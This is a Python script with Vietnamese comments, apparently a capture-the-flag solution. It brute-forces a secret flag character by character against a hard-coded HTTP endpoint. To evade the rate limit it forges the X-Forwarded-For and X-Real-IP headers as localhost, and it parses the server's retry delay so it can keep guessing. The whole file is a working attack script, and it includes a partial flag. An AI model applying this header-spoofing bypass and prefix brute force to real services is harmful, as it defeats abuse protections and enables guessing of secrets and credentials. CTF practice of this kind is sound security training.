import requests
import string
import time
import re

url = "http://23.179.17.92:5559/api/flag"
# Bạn có thể thử đổi URL thành url = "http://23.179.17.92:5559/api//flag" nếu muốn test Kịch bản B
charset = "e3i1" + string.ascii_uppercase + string.digits + string.ascii_lowercase + "_{}-!?@#$%^&*()[]" 
flag = "CIT{R@T3_L1m1t1nG_15_Bypass"

print("[*] Bắt đầu Bruteforce...")

while len(flag) < 32:
    found = False
    for char in charset:
        guess = flag + char
        
        while True:
            # Thử Bypass bằng IP Localhost thay vì IP ngẫu nhiên
            headers = {
                "X-Forwarded-For": "127.0.0.1",
                "X-Real-IP": "127.0.0.1",
            }
            
            try:
                r = requests.get(url, params={"guess": guess}, headers=headers, timeout=5)
                
                if r.status_code == 200:
                    print(f"\n[+] Tìm thấy tiền tố đúng: {guess}")
                    flag = guess
                    found = True
                    break
                    
                elif r.status_code == 429:
                    # Lấy số giây cần chờ từ chuỗi JSON server trả về
                    # Ví dụ: "message":"Too many requests. Retry in 21s."
                    try:
                        wait_time = int(re.search(r'Retry in (\d+)s', r.text).group(1))
                    except:
                        wait_time = 5 # Mặc định đợi 5s nếu không parse được
                        
                    print(f"\n[!] Bị Limit. Server yêu cầu đợi {wait_time}s. Đang ngủ...")
                    time.sleep(wait_time + 1) # Ngủ thêm 1s cho chắc chắn
                    continue # Sau khi ngủ xong, vòng lặp quay lại thử lại kí tự này
                    
                elif r.status_code == 400:
                    print(f"[*] Đang thử: {guess}".ljust(40), end="\r")
                    break
                    
                else:
                    print(f"\n[!] Lỗi không xác định - Mã: {r.status_code}")
                    break
                    
            except requests.exceptions.RequestException as e:
                print(f"\n[!] Lỗi kết nối: {e}")
                time.sleep(2)
                continue
                
        if found:
            break
            
    if not found:
        print("\n[!] Không tìm thấy kí tự tiếp theo. Bạn hãy thử thêm các kí tự vào biến `charset`.")
        break

print(f"\n[+] Flag hoàn chỉnh của bạn: {flag}")